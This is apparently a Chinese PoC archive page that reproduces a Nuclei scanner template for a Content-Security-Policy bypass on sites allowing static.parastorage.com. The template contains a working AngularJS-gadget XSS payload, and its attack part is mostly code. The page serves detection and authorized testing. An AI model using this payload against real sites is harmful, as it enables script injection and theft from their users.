---
title: 'parastorage-static-csp-bypass: Content-Security-Policy Bypass - Parastorage Static'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Parastorage Static
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/parastorage-static-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/5WBKcxrFxJ0WUzAjduTYBuGFFv2nYc-dhuZEzjRzATCcUQj2ILrrkIQ5VBSAY61jaF_UPQpyG9K2GWSAvtszSlF4mjU_j_PjuOtQbT4MqefHsx_TbiKQ2EajA6o
references:
- https://s4e.io/tools/parastorage-static-content-security-policy-bypass-scanner
- https://forum.wixstudio.com/t/what-does-static-parastorage-com-mean/12069/2
- https://forums.edge.arista.com/forum/ng-firewall/web-filter/31627-trouble-at-wix-com-and-parastorage-com-web-filter-says-so
---

# parastorage-static-csp-bypass: Content-Security-Policy Bypass - Parastorage Static

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5WBKcxrFxJ0WUzAjduTYBuGFFv2nYc-dhuZEzjRzATCcUQj2ILrrkIQ5VBSAY61jaF_UPQpyG9K2GWSAvtszSlF4mjU_j_PjuOtQbT4MqefHsx_TbiKQ2EajA6o) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Parastorage Static
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: parastorage-static-csp-bypass

info:
  name: Content-Security-Policy Bypass - Parastorage Static
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,parastorage-static,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "parastorage.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: parastorage_static_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="https://static.parastorage.com/services/third-party/angularjs/1.4.5/angular.min.js"></script><input autofocus ng-focus="$event.composedPath()|orderBy:\'[].constructor.from([1],alert)\'"></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "parastorage_static_csp_xss == true"
# digest: 4b0a00483046022100bc65c3b71ac757e82b58fe0161bcb02c336e6ed5b50574067b8c723b655b8a69022100e2fdd06d7ab67b2d92f94816c9e559505853a5efccc4e93fa60ee6e6de25b33f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_parastorage-static-csp-bypass-content-security-policy-bypass-parastorage-static.yaml`](../../pocs/2025/2025_parastorage-static-csp-bypass-content-security-policy-bypass-parastorage-static.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/parastorage-static-csp-bypass.yaml
- https://s4e.io/tools/parastorage-static-content-security-policy-bypass-scanner
- https://forum.wixstudio.com/t/what-does-static-parastorage-com-mean/12069/2
- https://forums.edge.arista.com/forum/ng-firewall/web-filter/31627-trouble-at-wix-com-and-parastorage-com-web-filter-says-so
